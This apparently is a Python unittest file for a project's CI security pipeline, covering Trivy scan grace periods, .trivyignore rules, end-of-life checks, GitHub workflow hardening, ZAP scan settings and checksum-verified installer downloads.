        notes = ci.release_notes(cl, "1.10.0-s1", "ghcr.io/o/r:1.10.0-s1")
        self.assertTrue(notes.startswith("Sicherheitsupdate: x\n\n- Debian: a 1 → 2\n\n---\n"))
        self.assertIn("`ghcr.io/o/r:1.10.0-s1`", notes)
        self.assertIn("./update.sh --offline", notes)
        self.assertIn("docker compose pull && docker compose up -d", notes)
        self.assertNotIn("--pull`", notes)
        self.assertNotIn("**Neu**", notes)
        self.assertIn("**Neu**\n- y", ci.release_notes(cl, "1.10.0", "i"))
        with self.assertRaises(SystemExit):
            ci.release_notes(cl, "1.10.1", "i")
        version = re.search(r'__version__ = "(.*?)"', (ROOT / "assetlotse" / "__init__.py").read_text()).group(1)
        ci.release_notes((ROOT / "CHANGELOG.md").read_text(), version, "i")    # the current version has a section

    def test_trivy_grace(self):
        today = dt.date(2026, 11, 25)
        report = {"Results": [
            {"Target": "debian", "Class": "os-pkgs", "Vulnerabilities": [
                {"VulnerabilityID": "CVE-1", "PkgName": "libzstd1", "InstalledVersion": "1.5.7+dfsg-1"},
                {"VulnerabilityID": "CVE-2", "PkgName": "openssl", "InstalledVersion": "3.5.9-1"},
                {"VulnerabilityID": "CVE-4", "PkgName": "sqlalchemy", "InstalledVersion": "2.1.8"}]},
            {"Target": "Python", "Class": "lang-pkgs", "Vulnerabilities": [
                {"VulnerabilityID": "CVE-3", "PkgName": "SQLAlchemy", "InstalledVersion": "2.1.8"}]},
            {"Target": "secrets", "Class": "secret", "Secrets": [{"RuleID": "x"}]}]}
        versions = ci.published_versions("# snapshot: x\nlibzstd1 1.5.7+dfsg-1\nopenssl 3.5.7-1\n",
                                         "sqlalchemy==2.1.8 ; python_version >= '3'\n")
        newer = ci.published_versions("libzstd1 1.5.7+dfsg-1\nopenssl 3.5.7-1\n", "sqlalchemy==2.1.8\n")
        rel = [{"tag": "v2.10.1", "date": dt.date(2026, 11, 24), "versions": versions},
               {"tag": "v2.10.0", "date": dt.date(2026, 11, 10), "versions": newer},
               {"tag": "v2.9.0", "date": dt.date(2026, 9, 1), "versions": ci.published_versions("", "")}]
        out, tol = ci.trivy_grace(report, rel, today)
        self.assertEqual([t["id"] for t in tol], ["CVE-1", "CVE-3"])          # same version as published
        self.assertEqual(tol[0]["until"], "2026-12-15")                       # 35 days from v2.10.0 (first with it)
        self.assertEqual([v["VulnerabilityID"] for v in out["Results"][0]["Vulnerabilities"]],
                         ["CVE-2", "CVE-4"])   # newer version; a Python name does not match a Debian package
        self.assertEqual(out["Results"][2]["Secrets"], [{"RuleID": "x"}])     # secrets are never let through
        self.assertEqual(len(report["Results"][0]["Vulnerabilities"]), 3)     # the input stays unchanged
        late = today + dt.timedelta(days=21)                                  # 35 days after v2.10.0 passed
        self.assertEqual(ci.trivy_grace(report, rel, late)[1], [])
        self.assertEqual(ci.trivy_grace(report, [], today)[1], [])            # nothing published: strict

    def test_trivyignore_needs_reason_and_expiry(self):
        today = dt.date(2026, 10, 25)
        ok = "# reason: only the XYZ parser, never called\nCVE-2026-1 exp:2027-01-31\n"
        self.assertEqual(ci.check_trivyignore(ok, today), ([], []))
        errors, _ = ci.check_trivyignore("CVE-2026-2 exp:2027-01-31\n", today)
        self.assertIn("no reason", errors[0])
        errors, _ = ci.check_trivyignore("# reason: checked\nCVE-2026-3\n", today)
        self.assertIn("no expiry date", errors[0])
        errors, warnings = ci.check_trivyignore("# reason: checked\nCVE-2026-4 exp:2026-01-01\n", today)
        self.assertEqual(errors, [])
        self.assertIn("expired", warnings[0])
        self.assertEqual(ci.check_trivyignore((ROOT / ".trivyignore").read_text(), today)[0], [])


# ====================================================================== eol_check.py
class EolTests(unittest.TestCase):
    ITEMS = [("python", "3.13", "Python 3.13"), ("debian", "13", "Debian 13 (trixie)")]

    def answers(self, py, deb):
        return {"python/3.13": {"result": {"eolFrom": py}}, "debian/13": {"eol": deb}}

    def test_thresholds(self):
        today = dt.date(2026, 10, 25)
        status, lines = eol_check.evaluate(self.ITEMS, self.answers("2029-10-31", "2030-06-30"), today)
        self.assertEqual(status, 0)
        self.assertTrue(all(l.startswith("::notice") for l in lines))
        status, lines = eol_check.evaluate(self.ITEMS, self.answers("2027-09-01", "2030-06-30"), today)   # < 12 months
        self.assertEqual(status, 0)
        self.assertTrue(lines[0].startswith("::warning"))
        status, lines = eol_check.evaluate(self.ITEMS, self.answers("2029-10-31", "2027-03-01"), today)   # < 6 months
        self.assertEqual(status, 1)
        self.assertTrue(lines[1].startswith("::error"))
        status, lines = eol_check.evaluate(self.ITEMS, {"python/3.13": {"result": {"eolFrom": None}},
                                                        "debian/13": {"eol": "2030-06-30"}}, today)
        self.assertEqual(status, 1)                                    # unknown end date: red, not silent

    def test_base_read_from_repository(self):
        items = eol_check.base(ROOT)
        self.assertEqual([i[:2] for i in items], [("python", "3.13"), ("debian", "13")])


# ====================================================================== Trivy flow with a stand-in Trivy
FAKE_TRIVY = """#!/bin/sh
echo "$@" >> "$FAKE_LOG"
[ "$1" = --version ] && { echo "Version: 0.75.0"; exit 0; }
[ -n "${FAKE_FAIL:-}" ] && exit 2
out=""; prev=""
for a in "$@"; do [ "$prev" = --output ] && out="$a"; prev="$a"; done
if [ -n "${FAKE_FINDING:-}" ]; then
  printf '{"Results":[{"Target":"Python","Class":"lang-pkgs","Vulnerabilities":[{"Severity":"HIGH","VulnerabilityID":"CVE-2026-9","PkgName":"urllib3","InstalledVersion":"2.7.0","FixedVersion":"2.8.0"}]}]}' > "$out"
else
  printf '{"Results":[{"Target":"Python"}]}' > "$out"
fi
"""


class TrivyFlowTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        for rel in (".github/trivy-scan.sh", ".github/trivy-report.sh", ".github/install-trivy.sh",
                    "scripts/ci.py", ".trivyignore"):
            (self.tmp / rel).parent.mkdir(parents=True, exist_ok=True)
            shutil.copy2(ROOT / rel, self.tmp / rel)
        self.bin = self.tmp / "bin"
        self.bin.mkdir()
        fake = self.bin / "trivy"
        fake.write_text(FAKE_TRIVY)
        fake.chmod(fake.stat().st_mode | stat.S_IEXEC)
        self.log = self.tmp / "calls.log"

    def scan(self, **env):
        e = dict(os.environ, PATH=f"{self.bin}:{os.environ['PATH']}", FAKE_LOG=str(self.log),
                 GITHUB_STEP_SUMMARY=str(self.tmp / "summary.md"), **env)
        return subprocess.run(["bash", str(self.tmp / ".github/trivy-scan.sh"), "image.tar", "Test"],
                              cwd=self.tmp, env=e, capture_output=True, text=True)

    @unittest.skipUnless(shutil.which("jq"), "needs jq (on the GitHub runner)")
    def test_no_findings_passes(self):
        r = self.scan()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        args = self.log.read_text()
        for flag in ("--input image.tar", "--severity HIGH,CRITICAL", "--ignore-unfixed", "--scanners vuln,secret",
                     f"--ignorefile {self.tmp}/.trivyignore"):
            self.assertIn(flag, args)
        self.assertIn("No HIGH/CRITICAL findings", (self.tmp / "summary.md").read_text())

    @unittest.skipUnless(shutil.which("jq"), "needs jq (on the GitHub runner)")
    def test_finding_stops_with_readable_cause(self):
        r = self.scan(FAKE_FINDING="1", CONSEQUENCE="nothing is published")
        self.assertEqual(r.returncode, 1)
        self.assertIn("::error title=Trivy::1 finding(s) – nothing is published", r.stdout)
        self.assertIn("::warning title=HIGH CVE-2026-9::urllib3 2.7.0 → fixed in 2.8.0", r.stdout)
        self.assertIn("| HIGH | CVE-2026-9 | urllib3 | 2.7.0 | 2.8.0 | Python |", (self.tmp / "summary.md").read_text())

    def grace(self, releases=(("urllib3==2.7.0", 10),)):
        """Saved published releases, newest first: (requirements line, days ago)."""
        d = self.tmp / "published"
        shutil.rmtree(d, ignore_errors=True)
        for n, (req, days_ago) in enumerate(releases):
            r = d / str(n)
            r.mkdir(parents=True)
            (r / "debian-packages.lock").write_text("# snapshot: x\nzlib1g 1\n")
            (r / "requirements.txt").write_text(req + "\n")
            (r / "tag").write_text(f"v2.10.{9 - n}")
            (r / "date").write_text((dt.date.today() - dt.timedelta(days=days_ago)).isoformat() + "T08:00:00Z")
        return str(d)

    @unittest.skipUnless(shutil.which("jq"), "needs jq (on the GitHub runner)")
    def test_same_version_as_published_passes_for_a_limited_time(self):
        r = self.scan(FAKE_FINDING="1", GRACE_DIR=self.grace())
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("::warning title=Temporary exception HIGH CVE-2026-9::urllib3 2.7.0", r.stdout)
        summary = (self.tmp / "summary.md").read_text()
        self.assertIn("Temporary exceptions (automatic)", summary)
        self.assertIn("| HIGH | CVE-2026-9 | urllib3 | 2.7.0 | 2.8.0 |", summary)
        self.assertIn("1 temporary exception(s) above", summary)

    @unittest.skipUnless(shutil.which("jq"), "needs jq (on the GitHub runner)")
    def test_no_exception_for_a_new_version_or_an_old_finding(self):
        r = self.scan(FAKE_FINDING="1", GRACE_DIR=self.grace((("urllib3==2.6.0", 3),)))   # published was older
        self.assertEqual(r.returncode, 1)
        # a newer release does not start the period again: counted from the first release with this version
        old = ci.GRACE_DAYS + 5
        r = self.scan(FAKE_FINDING="1", GRACE_DIR=self.grace((("urllib3==2.7.0", 2), ("urllib3==2.7.0", old))))
        self.assertEqual(r.returncode, 1)
        r = self.scan(FAKE_FINDING="1")                                                    # daily scan: strict
        self.assertEqual(r.returncode, 1)

    def test_scanner_failure_is_red(self):
        r = self.scan(FAKE_FAIL="1")
        self.assertEqual(r.returncode, 1)
        self.assertIn("the scan itself failed", r.stdout)

    def test_invalid_trivyignore_stops_before_scanning(self):
        (self.tmp / ".trivyignore").write_text("CVE-2026-1\n")
        r = self.scan()
        self.assertEqual(r.returncode, 1)
        self.assertIn("::error title=.trivyignore::", r.stdout)
        self.assertFalse(self.log.exists())

    def test_install_checks_sha256(self):
        src = (self.tmp / ".github/install-trivy.sh").read_text()
        self.assertRegex(src, r'TRIVY_VERSION="\d+\.\d+\.\d+"')
        self.assertRegex(src, r'TRIVY_SHA256="[0-9a-f]{64}"')
        self.assertIn("sha256sum -c", src)
        curl = self.bin / "curl"                                   # a download that is not the real one
        curl.write_text('#!/bin/sh\nwhile [ $# -gt 0 ]; do [ "$1" = -o ] && { echo bad > "$2"; }; shift; done\n')
        curl.chmod(0o755)
        dest = self.tmp / "inst"
        r = subprocess.run(["bash", str(self.tmp / ".github/install-trivy.sh"), str(dest)],
                           env=dict(os.environ, PATH=f"{self.bin}:{os.environ['PATH']}"), capture_output=True, text=True)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("does not match the fixed SHA-256", r.stdout)
        self.assertFalse((dest / "trivy").exists())


# ====================================================================== the workflow
class WorkflowTests(unittest.TestCase):
    J = jobs()

    def test_jobs(self):
        self.assertEqual(list(self.J), ["mode", "targets", "resolve", "prepare", "build", "test", "scan", "publish",
                                        "repair", "relock", "relock-commit", "scan-latest", "start-security-update",
                                        "eol"])
        for name, text in self.J.items():
            self.assertRegex(text, r"\n    timeout-minutes: \d+\n", name)

    def test_triggers_only_main_branch(self):
        on = WF.split("\non:\n", 1)[1].split("\npermissions:", 1)[0]
        self.assertIn("  push:\n    branches: [main]\n", on)
        self.assertIn("  pull_request:\n    branches: [main]\n", on)
        self.assertNotIn("tags:", on)
        self.assertIn("workflow_dispatch:", on)

    def test_permissions_minimal(self):
        self.assertIn("\npermissions: {}\n", WF)
        for name, text in self.J.items():
            perms = job_permissions(text)
            self.assertIsNotNone(perms, f"{name}: no permissions block")
            if name in ("publish", "relock-commit", "repair", "start-security-update"):
                self.assertIn("write", perms)
                self.assertIn("    environment: release\n", text, name)      # restricted to main in the settings
            else:
                self.assertNotIn("write", perms, name)
                self.assertNotIn("environment:", text, name)

    def test_pinned_actions_and_no_trivy_action(self):
        for ref in re.findall(r"uses:\s*(\S+)", WF):
            self.assertRegex(ref, r"@[0-9a-f]{40}$")
        uses = " ".join(re.findall(r"uses:\s*(\S+)", WF))
        self.assertNotIn("aquasecurity/", uses)                      # no Trivy GitHub Action at all
        self.assertEqual(WF.count('.github/install-trivy.sh "${RUNNER_TEMP}/trivy"'), 2)   # scan + daily scan

    def test_no_stored_git_credentials(self):
        checkouts = re.findall(r"uses: actions/checkout@\S+.*?(?=\n      - |\Z)", WF, re.S)
        self.assertEqual(len(checkouts), len(self.J) - 1)                 # start-security-update checks nothing out
        self.assertNotIn("actions/checkout", self.J["start-security-update"])
        for c in checkouts:
            self.assertIn("persist-credentials: false", c)
        self.assertNotIn("credential.helper", WF)
        self.assertNotIn("git config --global", WF)

    def test_order_build_test_scan_publish(self):
        self.assertIn("needs: [prepare, build]\n", self.J["test"])
        self.assertIn("needs: [prepare, build]\n", self.J["scan"])
        self.assertIn("needs: [prepare, build, test, scan]", self.J["publish"])
        self.assertIn("needs.prepare.outputs.publish == 'true' && needs.build.result == 'success' && "
                      "needs.test.result == 'success' && needs.scan.result == 'success'", self.J["publish"])
        self.assertIn("publish: ${{ needs.mode.outputs.publish == 'true' && steps.prep.outputs.skip != 'true' }}",
                      self.J["prepare"])
        self.assertIn("push: false", self.J["build"])
        self.assertIn("no-cache: true", self.J["build"])
        self.assertNotIn("cache-from", WF)
        self.assertIn('--entrypoint python "$REF" -m pytest', self.J["test"])
        self.assertIn(".github/trivy-scan.sh", self.J["scan"])
        for name in ("prepare", "build", "publish"):
            self.assertNotIn("install-trivy", self.J[name])
            self.assertNotIn("trivy-scan", self.J[name])

    def test_both_architectures_natively(self):
        for job in ("resolve", "build", "test"):
            self.assertIn("- { arch: amd64, runner: ubuntu-latest }", self.J[job])
            self.assertIn("- { arch: arm64, runner: ubuntu-24.04-arm }", self.J[job])
            self.assertIn("runs-on: ${{ matrix.runner }}", self.J[job])
        self.assertIn("platforms: linux/${{ matrix.arch }}", self.J["build"])
        self.assertIn("arch: [amd64, arm64]", self.J["scan"])
        self.assertIn("is not ${ARCH}", self.J["test"])                      # really tested on that architecture
        self.assertNotIn("setup-qemu", WF)                                   # no emulation
        pub = self.J["publish"]
        self.assertIn('imagetools create --tag "$first" "${first}-amd64" "${first}-arm64"', pub)
        self.assertIn("assetlotse-${NAME}-${a}.tar.gz", pub)                 # files for installing without internet
        self.assertIn('"$assets/env.example"', pub)                         # GitHub renames ".env.example"
        self.assertIn('"$assets/update.sh"', pub)

    def test_fixable_finding_starts_the_security_update(self):
        # owner's decision 2026-12-10: a fix for a HIGH/CRITICAL finding in latest is published right away
        scan = self.J["scan-latest"]
        self.assertIn("fixable: ${{ steps.scan.outputs.fixable }}", scan)
        self.assertIn("[.Results[]?.Vulnerabilities[]?] | length", scan)
        self.assertIn("rm -f trivy.json", scan)                         # no stale report from the other architecture
        start = self.J["start-security-update"]
        self.assertIn("needs: scan-latest", start)
        self.assertIn("always() && needs.scan-latest.outputs.fixable == 'true' && github.event_name == 'schedule' "
                      "&& github.ref == 'refs/heads/main'", start)
        self.assertEqual(job_permissions(start).strip(), "actions: write")
        self.assertIn("-f 'inputs[mode]=security-update' -F 'inputs[publish]=true'", start)
        for word in ("trivy", "docker ", "pytest"):
            self.assertNotIn(word, start)                               # nothing that reads foreign data runs here

    def test_never_overwrite_and_latest_last(self):
        pub = self.J["publish"]
        check = pub.index('python3 scripts/ci.py registry-platforms')
        self.assertLess(check, pub.index('[ "$pushed" = true ] || push_image'))
        self.assertIn('if [ "$state" != missing ]', pub)                     # fails closed
        self.assertNotIn("imagetools inspect", WF)                            # its errors would look like "missing"
        self.assertLess(pub.index("check-changes"), pub.index("docker/login-action"))
        self.assertLess(pub.index("git apply"), pub.index('for t in "${tags[@]:1}"'))
        release = pub[pub.index('if [ "$KIND" = release ]'):pub.index("          else\n")]
        self.assertLess(release.index("git tag"), release.index("push_image"))    # tag first: a re-run resumes
        self.assertIn("push --atomic origin HEAD:refs/heads/main", pub)
        self.assertIn('http.https://github.com/.extraheader="$auth"', pub)
        self.assertIn("check-changes", self.J["relock-commit"])
        # GitHub release page only after the images, "Latest" only together with the latest tag
        self.assertLess(pub.index('for t in "${tags[@]:1}"'), pub.index("gh release create"))
        self.assertIn('--verify-tag', pub)
        self.assertIn('[[ ",${TAGS}," != *":latest,"* ]] || latest=true', pub)
        self.assertNotIn("gh release", "".join(v for k, v in self.J.items() if k not in ("publish", "repair")))
        self.assertIn('[ "$VERSION_EXISTS" = true ]', self.J["prepare"])
        self.assertIn("points to another commit", self.J["prepare"])

    def test_security_update_flow(self):
        b = self.J["prepare"]
        refresh = b.index("python3 scripts/lock.py apply")
        self.assertLess(b.index("unreleased program changes"), refresh)
        self.assertLess(refresh, b.index('lock.py changes --since "$published"'))   # against what is published
        self.assertLess(b.index("plan-security"), b.index("ci.py changelog"))
        self.assertIn("nothing to do.", b)
        prep = b[b.index("- name: Prepare"):]
        self.assertNotIn("GH_TOKEN", prep)
        # third-party containers (base image) only run where there is no token at all
        for job in ("targets", "resolve"):
            self.assertNotIn("secrets.", self.J[job])
            self.assertNotIn("login-action", self.J[job])
        self.assertIn("lock.py resolve", self.J["resolve"])
        self.assertIn("lock.py targets", self.J["targets"])

    def test_artifacts_downloaded_by_name(self):
        for block in re.findall(r"uses: actions/download-artifact@\S+.*?(?=\n      - |\Z)", WF, re.S):
            # downloading "all" failed on GitHub: always by name or a narrow pattern
            self.assertTrue("name:" in block or re.search(r"pattern: (resolved|image)-\*", block), block)

    def test_selftests_on_runner_others_in_image(self):
        t = self.J["test"]
        self.assertIn("python3 -m pytest -q -p no:cacheprovider --noconftest -rfE tests/test_supply_chain.py", t)
        self.assertIn("--ignore=tests/test_supply_chain.py tests", t)

    def test_one_release_at_a_time(self):
        self.assertIn("'docker-release'", WF)
        self.assertIn("cancel-in-progress: false", WF)

    def test_daily_scan_and_base_check(self):
        self.assertIn("docker logout ghcr.io", self.J["scan-latest"])
        self.assertLess(self.J["scan-latest"].index("docker logout"), self.J["scan-latest"].index("install-trivy"))
        self.assertIn("python3 scripts/eol_check.py", self.J["eol"])



class ZapScanTests(unittest.TestCase):
    """ZAP scan as part of the monthly code audit: schedule, scope, pinning, no secrets (same in all programs)."""

    def setUp(self):
        base = Path(__file__).resolve().parent.parent
        self.yml = (base / ".github" / "workflows" / "zap-scan.yml").read_text(encoding="utf-8")
        self.sh = (base / "scripts/zap-scan.sh").read_text(encoding="utf-8")

    def test_only_in_the_week_before_patch_day_or_by_hand(self):
        self.assertRegex(self.yml, r"cron: '\d+ [0-5] \* \* 2'")
        self.assertIn("sh scripts/patchday.sh \"$(date -u -d '+7 days' +%F)\"", self.yml)
        self.assertIn("workflow_dispatch:", self.yml)
        paths = self.yml.split("pull_request:")[1].split("\npermissions:")[0]
        for p in re.findall(r"- (\S+)", paths):
            self.assertIn("zap", p.lower(), "pull requests only when the scan itself changes")

    def test_read_only_and_pinned(self):
        self.assertIn("\npermissions: {}\n", self.yml)
        self.assertNotIn(": write", self.yml)
        for u in re.findall(r"uses: (\S+)", self.yml):
            self.assertRegex(u, r"@[0-9a-f]{40}$")
        self.assertRegex(self.yml, r"ZAP_IMAGE: ghcr\.io/zaproxy/zaproxy:stable@sha256:[0-9a-f]{64}\n")

    def test_patchday_script_matches_ci_rule(self):
        # scripts/patchday.sh (used by the ZAP scan) and ci.is_patchday must agree – the same rule everywhere
        script = Path(__file__).resolve().parent.parent / "scripts" / "patchday.sh"
        start = dt.date(2026, 11, 1)
        for n in range(400):
            d = start + dt.timedelta(n)
            rc = subprocess.run(["sh", str(script), d.isoformat()]).returncode
            self.assertEqual(rc == 0, ci.is_patchday(d), d)

    def test_script_throwaway_container_no_login_alerts_in_log(self):
        self.assertTrue(self.sh.startswith("#!/bin/sh"))
        self.assertIn('-t "$scheme://$APP:$APP_PORT"', self.sh)
        self.assertIn('OUT="$(cd "$OUT" && pwd)"', self.sh)
        self.assertIn("scanner.maxScanDurationInMins=$MINUTES", self.sh)
        self.assertNotRegex(self.sh, r"(?i)--auth|password=")
        self.assertIn("ZAP-ALERTS-BEGIN", self.sh)
        self.assertIn("ZAP-ALERTS-END", self.sh)

if __name__ == "__main__":
    unittest.main()


class DockerSaveTests(unittest.TestCase):
    """Daily scan of 8 and 9 Nov 2026 (ubuntu-26.04 runner, containerd image store): "docker save" of a tag pulled
    for one platform tried to export the whole multi-arch index and failed with "content digest … not found"."""

    def test_every_save_names_the_platform(self):
        saves = [line.strip() for line in WF.splitlines() if re.search(r"\bdocker save\b", line)
                 and not line.lstrip().startswith("#")]
        self.assertTrue(saves)
        for line in saves:
            with self.subTest(line=line):
                self.assertIn('--platform "linux/${a}"', line)
